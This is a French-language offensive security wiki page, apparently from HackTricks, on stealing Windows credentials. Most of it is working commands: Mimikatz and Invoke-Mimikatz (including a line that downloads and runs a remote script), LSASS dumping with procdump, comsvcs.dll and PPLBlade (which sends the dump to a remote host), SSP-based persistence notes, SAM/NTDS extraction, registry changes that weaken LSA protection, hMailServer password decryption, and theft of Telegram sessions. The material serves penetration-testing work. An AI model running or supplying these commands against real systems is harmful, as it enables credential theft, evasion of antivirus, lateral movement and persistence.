# Vol d’identifiants Windows

{{#include ../../banners/hacktricks-training.md}}

## Identifiants Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Découvrez d'autres choses que Mimikatz peut faire sur** [**cette page**](credentials-mimikatz.md)**.**

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Découvrez ici quelques protections possibles des identifiants.**](credentials-protections.md) **Ces protections pourraient empêcher Mimikatz d'extraire certains identifiants.**

## Identifiants avec Meterpreter

Utilisez le [**Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **que** j’ai créé pour **rechercher des mots de passe et des hashes** sur la machine victime.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## Contournement de l’AV

### Procdump + Mimikatz

Comme **Procdump de** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**est un outil Microsoft légitime**, il n’est pas détecté par Defender.\
Vous pouvez utiliser cet outil pour **réaliser un dump du processus lsass**, **télécharger le dump** et **extraire** les **identifiants localement** à partir du dump.

Vous pouvez également utiliser [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Ce processus est effectué automatiquement avec [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Remarque** : certains **AV** peuvent **détecter** l’utilisation de **procdump.exe pour dumper lsass.exe** comme **malveillante**, car ils **détectent** les chaînes **"procdump.exe" et "lsass.exe"**. Il est donc plus **furtif** de **passer** en **argument** le **PID** de lsass.exe à procdump **plutôt que** le **nom lsass.exe.**

### Dump de lsass avec **comsvcs.dll**

Une DLL nommée **comsvcs.dll**, située dans `C:\Windows\System32`, est chargée de **dumper la mémoire des processus** en cas de plantage. Cette DLL comprend une **fonction** nommée **`MiniDumpW`**, conçue pour être appelée à l’aide de `rundll32.exe`.\
Les deux premiers arguments n’ont pas d’importance, mais le troisième se compose de trois éléments. Le premier est l’ID du processus à dumper, le deuxième indique l’emplacement du fichier dump et le troisième doit impérativement être le mot **full**. Il n’existe aucune autre option.\
Après l’analyse de ces trois éléments, la DLL crée le fichier dump et y transfère la mémoire du processus spécifié.\
Il est possible d’utiliser **comsvcs.dll** pour dumper le processus lsass, ce qui évite d’avoir à téléverser et exécuter procdump. Cette méthode est décrite en détail à [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

La commande suivante permet de l’exécuter :

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Vous pouvez automatiser ce processus avec** [**lssasy**](https://github.com/Hackndo/lsassy)**.**

### **Dump de lsass avec le Gestionnaire des tâches**

1. Faites un clic droit sur la barre des tâches, puis cliquez sur Gestionnaire des tâches.
2. Cliquez sur Plus de détails.
3. Recherchez le processus « Local Security Authority Process » dans l’onglet Processus.
4. Faites un clic droit sur le processus « Local Security Authority Process », puis cliquez sur « Créer un fichier dump ».

### Dump de lsass avec procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) est un binaire signé par Microsoft qui fait partie de la suite [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Un dump de crash complet du système déjà existant, ou une copie compressée dans un dossier utilisateur accessible, peut contenir des identifiants utiles pour une analyse hors ligne. Des noms de fichiers tels que `MEMORY.DMP` et `MEMORY.7z` sont uniquement des pistes à examiner : vérifiez leur provenance et leur accessibilité, et ne supposez pas qu’ils contiennent des identifiants exploitables ou à jour.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## Extraction hors ligne d’identifiants à partir d’instantanés de VM

Une sauvegarde lisible de VM peut contenir une **image mémoire de l’invité** enregistrée, même sans accès à l’invité en cours d’exécution ni à LSASS. Pour VMware, repérez les métadonnées d’instantané `.vmsn` et, s’il est présent, le fichier `.vmem` associé ; ne confondez ni l’un ni l’autre avec une image disque `.vmdk`. `VMkatz` analyse les instantanés ou les répertoires de VM et peut récupérer dans la mémoire de l’invité des [identifiants de sessions d’ouverture de session Windows](credentials-mimikatz.md), tels que des hashes et des tickets. Il peut également examiner les disques virtuels à la recherche de données SAM/LSA. L’accès aux fichiers de sauvegarde est le prérequis ; les droits de débogage sur la VM en cours d’exécution ne le sont pas.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

L’exemple de Checkpoint a récupéré un hash NT de l’Administrateur **local** à partir d’un instantané d’une VM autonome. Il ne s’est authentifié auprès du domaine qu’après vérification distincte de la réutilisation du mot de passe ; un hash local provenant d’une sauvegarde n’est pas intrinsèquement un identifiant de domaine. Sur un hôte à mémoire limitée, VMkatz peut analyser et libérer les pages de façon incrémentielle, mais copier l’instantané sur un hôte d’analyse plus puissant peut tout de même être préférable.<sup>[[17]](#references)[[18]](#references)</sup>

## Dumping lsass avec PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) est un outil de dump de processus protégés qui prend en charge l’obfuscation des dumps mémoire et leur transfert vers des postes de travail distants sans les écrire sur le disque.

**Fonctionnalités clés** :

1. Contournement de la protection PPL
2. Obfuscation des fichiers de dump mémoire pour contourner les mécanismes de détection de Defender fondés sur les signatures
3. Téléversement du dump mémoire via les méthodes de transfert RAW et SMB sans l’écrire sur le disque (dump fileless)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## LalsDumper – Dumping de LSASS basé sur SSP sans MiniDumpWriteDump

Ink Dragon utilise un dumper en trois étapes baptisé **LalsDumper**, qui n’appelle jamais `MiniDumpWriteDump` ; les hooks EDR sur cette API ne se déclenchent donc jamais :<sup>[[3]](#references)</sup>

1. **Loader de l’étape 1 (`lals.exe`)** – recherche dans `fdp.dll` un placeholder composé de 32 caractères `d` minuscules, le remplace par le chemin absolu vers `rtu.txt`, enregistre la DLL modifiée sous le nom `nfdp.dll`, puis appelle `AddSecurityPackageA("nfdp","fdp")`. Cela force **LSASS** à charger la DLL malveillante comme nouveau Security Support Provider (SSP).
2. **Étape 2 dans LSASS** – lorsque LSASS charge `nfdp.dll`, la DLL lit `rtu.txt`, applique un XOR à chaque octet avec `0x20`, puis mappe le blob décodé en mémoire avant de transférer l’exécution.
3. **Étape 3 : dumper** – le payload mappé réimplémente la logique MiniDump en utilisant des **syscalls directs** résolus à partir de noms d’API hachés (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Un export dédié nommé `Tom` ouvre `%TEMP%\<pid>.ddt`, écrit un dump compressé de LSASS dans le fichier, puis ferme le handle afin que l’exfiltration puisse avoir lieu plus tard.

Notes pour l’opérateur :

* Gardez `lals.exe`, `fdp.dll`, `nfdp.dll` et `rtu.txt` dans le même répertoire. L’étape 1 remplace le placeholder codé en dur par le chemin absolu vers `rtu.txt` ; les séparer rompt donc la chaîne.
* L’enregistrement se fait en ajoutant `nfdp` à `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Vous pouvez ajouter vous-même cette valeur pour que LSASS recharge le SSP à chaque démarrage.
* Les fichiers `%TEMP%\*.ddt` sont des dumps compressés. Décompressez-les localement, puis utilisez Mimikatz/Volatility pour extraire les identifiants.
* L’exécution de `lals.exe` nécessite des droits admin/SeTcb pour que `AddSecurityPackageA` réussisse ; dès que l’appel renvoie un résultat, LSASS charge de manière transparente le SSP malveillant et exécute l’étape 2.
* Supprimer la DLL du disque ne la décharge pas de LSASS. Supprimez l’entrée du registre et redémarrez LSASS (redémarrage de la machine), ou laissez-la en place pour une persistance à long terme.

## CrackMapExec

### Dump des hashes SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### Dump des secrets LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### Extraire le NTDS.dit du contrôleur de domaine cible

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### Extraire l’historique des mots de passe NTDS.dit depuis le DC cible

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### Afficher l’attribut pwdLastSet pour chaque compte NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## Vol de SAM & SYSTEM

Ces fichiers doivent être **situés** dans _C:\windows\system32\config\SAM_ et _C:\windows\system32\config\SYSTEM._ Mais **vous ne pouvez pas simplement les copier de manière classique**, car ils sont protégés.

### Depuis le registre

Le moyen le plus simple de voler ces fichiers est d’en obtenir une copie depuis le registre :

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Téléchargez** ces fichiers sur votre machine Kali et **extrayez les hashes** à l’aide de :

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### Cliché instantané des volumes

Vous pouvez copier des fichiers protégés à l’aide de ce service. Vous devez être administrateur.

Pour suivre une autre procédure utilisant des clichés instantanés déjà exposés sur un partage réseau accessible en lecture, consultez [SMB Previous Versions](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### Using vssadmin

Le binaire vssadmin n’est disponible que dans les versions Windows Server.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Mais vous pouvez faire la même chose depuis **Powershell**. Voici un exemple de **copie du fichier SAM** (le disque dur utilisé est « C: » et le fichier est enregistré dans C:\users\Public), mais vous pouvez utiliser cette méthode pour copier n’importe quel fichier protégé :

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Code du livre : [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Enfin, vous pouvez également utiliser le [**script PS Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) pour créer une copie de SAM, SYSTEM et ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## **Identifiants Active Directory - NTDS.dit**

Le fichier **NTDS.dit** est considéré comme le cœur d’**Active Directory** et contient des données essentielles sur les objets utilisateur, les groupes et leurs appartenances. C’est là que sont stockés les **hashes de mots de passe** des utilisateurs du domaine. Ce fichier est une base de données **Extensible Storage Engine (ESE)** située dans **_%SystemRoom%/NTDS/ntds.dit_**.

Cette base de données comporte trois tables principales :

- **Table Data** : cette table stocke les informations sur des objets tels que les utilisateurs et les groupes.
- **Table Link** : elle suit les relations, comme les appartenances aux groupes.
- **Table SD** : les **descripteurs de sécurité** de chaque objet y sont stockés afin de garantir la sécurité et le contrôle d’accès des objets concernés.

Les recherches de Christoffer Andersson sur la couche base de données décrivent ces tables et leur comportement selon les versions plus en détail.<sup>[[8]](#references)</sup>

Windows utilise _Ntdsa.dll_ pour interagir avec ce fichier, et celui-ci est utilisé par _lsass.exe_. Une **partie** du fichier **NTDS.dit** peut donc se trouver **dans la mémoire de `lsass`** (il est probable que les données consultées le plus récemment s’y trouvent grâce à un **cache** qui améliore les performances).

#### Déchiffrer les hashes dans NTDS.dit

Le hash est chiffré trois fois :

1. Déchiffrer la clé de chiffrement des mots de passe (**PEK**) avec le **BOOTKEY** et **RC4**.
2. Déchiffrer le **hash** avec la **PEK** et **RC4**.
3. Déchiffrer le **hash** avec **DES**.

La **PEK** a la **même valeur sur chaque contrôleur de domaine**, mais elle est **chiffrée** dans **NTDS.dit** avec le **BOOTKEY** propre au DC, issu de la ruche **SYSTEM** de ce contrôleur de domaine. L’extraction des identifiants nécessite donc à la fois **NTDS.dit** et **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Une [technique de redirection de la table des handles du noyau](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) distincte peut copier un objet fichier NTDS déjà ouvert sans VSS, mais nécessite une primitive de lecture/écriture arbitraire du noyau sur le contrôleur de domaine.<sup>[[16]](#references)</sup>

### Copier NTDS.dit avec Ntdsutil

Disponible depuis Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Vous pouvez également utiliser l’astuce de la [**copie instantanée de volume**](#stealing-sam-and-system) pour copier le fichier **ntds.dit**. N’oubliez pas que vous aurez également besoin d’une copie du **fichier SYSTEM** (là encore, vous pouvez [**l’extraire du registre ou utiliser l’astuce de la copie instantanée de volume**](#stealing-sam-and-system)).

### **Extraction des hashes depuis NTDS.dit**

Une fois que vous avez **obtenu** les fichiers **NTDS.dit** et **SYSTEM**, vous pouvez utiliser des outils comme _secretsdump.py_ pour **extraire les hashes** :

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Vous pouvez également **les extraire automatiquement** en utilisant un utilisateur valide du domaine avec des privilèges d’administrateur :

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Pour les **fichiers NTDS.dit volumineux**, il est recommandé de les extraire avec [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Enfin, vous pouvez également utiliser le **module metasploit** : _post/windows/gather/credentials/domain_hashdump_ ou **mimikatz** `lsadump::lsa /inject`

### **Extraction des objets de domaine de NTDS.dit vers une base de données SQLite**

Les objets NTDS peuvent être extraits vers une base de données SQLite avec [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). L’outil extrait non seulement les secrets, mais aussi l’intégralité des objets et de leurs attributs, afin de permettre d’extraire davantage d’informations lorsque le fichier NTDS.dit brut a déjà été récupéré.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

La ruche `SYSTEM` est facultative, mais permet le déchiffrement des secrets (hashes NT et LM, identifiants supplémentaires tels que les mots de passe en clair, les clés Kerberos ou de trust, et les historiques de mots de passe NT et LM). Entre autres informations, les données suivantes sont extraites : comptes utilisateur et machine avec leurs hashes, indicateurs UAC, horodatage de la dernière connexion et du dernier changement de mot de passe, descriptions des comptes, noms, UPN, SPN, groupes et appartenances récursives, arborescence des unités organisationnelles et appartenances, domaines de confiance avec le type, la direction et les attributs des trusts...

## Lazagne

Téléchargez le binaire [ici](https://github.com/AlessandroZ/LaZagne/releases). Vous pouvez utiliser ce binaire pour extraire des identifiants de plusieurs logiciels.

```
lazagne.exe all
```

## Autres outils pour extraire des identifiants de SAM et LSASS

### Windows credentials Editor (WCE)

Cet outil permet d’extraire des identifiants de la mémoire. Téléchargez-le depuis : [http://www.ampliasecurity.com/research/windows-credentials-editor/](http://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Extraire les identifiants du fichier SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Extraire les identifiants du fichier SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Téléchargez-le depuis :[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) et **exécutez-le** : les mots de passe seront extraits.

## Extraction de données des sessions RDP inactives et affaiblissement des contrôles de sécurité

Le RAT FinalDraft d’Ink Dragon inclut un tasker `DumpRDPHistory`, dont les techniques sont utiles à tout red-teamer :<sup>[[3]](#references)</sup>

### Collecte de télémétrie de type DumpRDPHistory

* **Cibles RDP sortantes** – analysez chaque ruche utilisateur à `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Chaque sous-clé stocke le nom du serveur, `UsernameHint` et l’horodatage de la dernière écriture. Vous pouvez reproduire la logique de FinalDraft avec PowerShell :

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Preuves de connexions RDP entrantes** – interrogez le journal `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` pour les ID d’événement **21** (ouverture de session réussie) et **25** (déconnexion) afin d’identifier qui a administré la machine :

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Une fois que vous savez quel Domain Admin se connecte régulièrement, dump LSASS (avec LalsDumper/Mimikatz) tant que sa session **déconnectée** existe encore. Le fallback CredSSP + NTLM laisse son verifier et ses tokens dans LSASS, qui peuvent ensuite être rejoués via SMB/WinRM pour récupérer `NTDS.dit` ou établir une persistance sur les contrôleurs de domaine.

### Dégradations du registre ciblées par FinalDraft

Le même implant modifie également plusieurs clés du registre pour faciliter le vol d’identifiants :<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` désactive Restricted Admin pour le RDP entrant ; cela n’active **pas** le pass-the-hash via ce mode. Définir la valeur sur `0` autorise Restricted Admin sur la destination, mais le client doit demander `/RestrictedAdmin` ou utiliser une stratégie qui impose Restricted Admin.<sup>[[14]](#references)</sup> Un hash seul ne confère pas de droits d’administrateur à distance ; voir [prérequis d’authentification RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` désactive le filtrage des jetons UAC afin que les administrateurs locaux obtiennent des jetons sans restriction sur le réseau.
* `DSRMAdminLogonBehavior=2` permet à l’administrateur DSRM de se connecter lorsque le DC est en ligne, offrant aux attaquants un autre compte intégré à privilèges élevés.
* `RunAsPPL=0` supprime les protections PPL de LSASS, rendant l’accès à la mémoire trivial pour les outils de dump tels que LalsDumper.

## Identifiants de configuration de hMailServer (post-compromission)

Vérifiez les fichiers de configuration exacts `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` et `C:\ProgramData\hMailServer\hMailServer.ini`, selon l’agencement de l’installation. Une valeur ` [Security] AdministratorPassword=` lisible et non vide est un hash du mot de passe d’administration de hMailServer ; ce n’est pas une preuve qu’il s’agit du mot de passe d’un administrateur Windows. Si cet identifiant est récupéré, tout pivot vers un compte Windows nécessite de vérifier séparément la réutilisation du mot de passe et les droits de connexion.

Pour les installations utilisant une base de données SQL CE, la valeur distincte `[Database] Password=` dans le fichier INI protège la base de données. Dans les installations anciennes, cette valeur est chiffrée avec Blowfish à l’aide de la clé statique `THIS_KEY_IS_NOT_SECRET` et de permutations d’endianness sur des mots de 4 octets. Utilisez la chaîne hexadécimale du fichier INI avec cet extrait Python :<sup>[[2]](#references)</sup>

Vérifiez d’abord que le compte actuel peut lire **à la fois** le fichier INI et la base de données SQL CE `.sdf` correspondante. Le mot de passe du fichier INI protège la base de données ; il est distinct des hashes des comptes de boîtes aux lettres qui y sont stockés. Inspectez ou mettez à niveau une **copie** d’une base de données en cours d’utilisation, jamais le fichier actif.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Avec le mot de passe en clair, copiez la base de données SQL CE pour éviter les verrous de fichier, chargez le fournisseur 32 bits et effectuez une mise à niveau si nécessaire avant d’interroger les hachages :

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

La colonne `accountpassword` utilise le format de hachage hMailServer (mode hashcat `1421`). Un mot de passe de boîte aux lettres cracké ne permet de pivoter vers un utilisateur Windows que si ce mot de passe est réutilisé par un compte local/de domaine et que ce compte dispose des droits de connexion à distance requis.

## Interception du callback de connexion LSA (LsaApLogonUserEx2)

Certains outils capturent les **mots de passe de connexion en clair** en interceptant le callback de connexion LSA `LsaApLogonUserEx2`. L’idée consiste à hooker ou à envelopper le callback du package d’authentification afin de capturer les identifiants **pendant la connexion** (avant le hachage), puis de les écrire sur disque ou de les renvoyer à l’opérateur. Cette technique est généralement mise en œuvre à l’aide d’un helper qui s’injecte dans LSA ou s’y enregistre, puis consigne chaque événement de connexion interactive/réseau réussi avec le nom d’utilisateur, le domaine et le mot de passe.<sup>[[1]](#references)</sup>

Notes opérationnelles :
- Nécessite des droits d’administrateur local/SYSTEM pour charger le helper dans le chemin d’authentification.
- Les identifiants capturés apparaissent uniquement lors d’une connexion (interactive, RDP, de service ou réseau, selon le hook).

## Identifiants de connexion enregistrés dans SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) stocke les informations de connexion enregistrées dans un fichier `sqlstudio.bin` propre à chaque utilisateur. Des outils de dump dédiés peuvent analyser le fichier et récupérer les identifiants SQL enregistrés. Dans les shells qui ne renvoient que la sortie des commandes, le fichier est souvent exfiltré en l’encodant en Base64 et en l’affichant sur stdout.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Du côté de l’opérateur, reconstruisez le fichier et exécutez le dumper localement pour récupérer les identifiants :

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## Vol de session de navigateur et de cookies via Chrome DevTools Protocol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## Vol de session `tdata` de Telegram Desktop

Telegram Desktop conserve les données d’autorisation et l’état du compte dans son répertoire **`tdata`**. Une session copiée peut être chargée par des outils compatibles pour s’authentifier sans le mot de passe du compte, tant que cette autorisation reste valide ; si le chiffrement des données locales est activé, le stealer a également besoin du code d’accès. Une session authentifiée peut alors révéler des données d’identité, des métadonnées sur les conversations et les appartenances, des messages et des médias téléchargeables.<sup>[[10]](#references)</sup>

### Découverte et acquisition

Recherchez dans les installations classiques et portables ; les noms des packages du Microsoft Store varient. Énumérez donc les répertoires de packages contenant `TelegramMessenge` et inspectez leur sous-arborescence `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Si les lectures ordinaires échouent et que le jeton du processus **contient déjà et active** `SeBackupPrivilege`, l’accès tenant compte des sauvegardes constitue une solution de repli ; il n’obtient pas le privilège et n’élève pas les droits du processus. `CreateFileW` avec `FILE_FLAG_BACKUP_SEMANTICS` peut demander une sémantique de sauvegarde/restauration et contourner les contrôles de sécurité des fichiers lorsque les privilèges requis sont présents dans le jeton, mais le drapeau seul ne contourne pas un verrou de partage incompatible.<sup>[[10]](#references)[[11]](#references)</sup>

Pour les fichiers actifs verrouillés, créez/lisez une **Volume Shadow Copy** ; pour les fichiers bloqués par les ACL, `robocopy /B` utilise le mode sauvegarde et contourne les ACL des fichiers et des répertoires.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Un implant soucieux de la bande passante peut d’abord envoyer uniquement l’inventaire des chemins de fichiers, recevoir un identifiant d’instantané ainsi que les chemins déjà stockés par le C2, puis téléverser uniquement les fichiers manquants. Par conséquent, de petits transferts incrémentiels après l’énumération récursive de `tdata` peuvent tout de même signaler un vol de session réussi.<sup>[[10]](#references)</sup>

### Détection et confinement

Corrélez l’accès récursif à `tdata` par un processus autre que Telegram avec l’activation de `SeBackupPrivilege`, l’ouverture de fichiers avec la sémantique de sauvegarde, l’activité VSS ou un processus enfant `robocopy.exe` utilisant `/B`. Recherchez également une énumération rapide de `%APPDATA%` et de `%LOCALAPPDATA%\Packages`, suivie de connexions sortantes depuis le même processus. Après une compromission, utilisez **Paramètres → Appareils** (ou **Confidentialité et sécurité → Sessions actives**) pour mettre fin aux sessions non reconnues ; activer la validation en deux étapes ne révoque pas à lui seul une autorisation déjà volée.<sup>[[10]](#references)[[13]](#references)</sup>

## Vol de passkeys / identifiants WebAuthn depuis Chrome sous Windows

Si l’exécution de code est obtenue en tant qu’**utilisateur victime** sur un hôte Windows utilisant **Chrome + des passkeys synchronisées avec Google Password Manager**, les passkeys deviennent une cible intéressante après l’exploitation, même **sans droits d’administrateur/SYSTEM**.<sup>[[4]](#references)</sup>

### Artefacts locaux intéressants

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** stocke des enregistrements **`WebauthnCredentialSpecifics`** encodés en protobuf. Un processus exécuté sous le même utilisateur peut énumérer le **RP ID**, le **nom d’utilisateur**, l’**ID d’identifiant** et le matériel de clé privée chiffré des passkeys synchronisées.<sup>[[5]](#references)</sup>
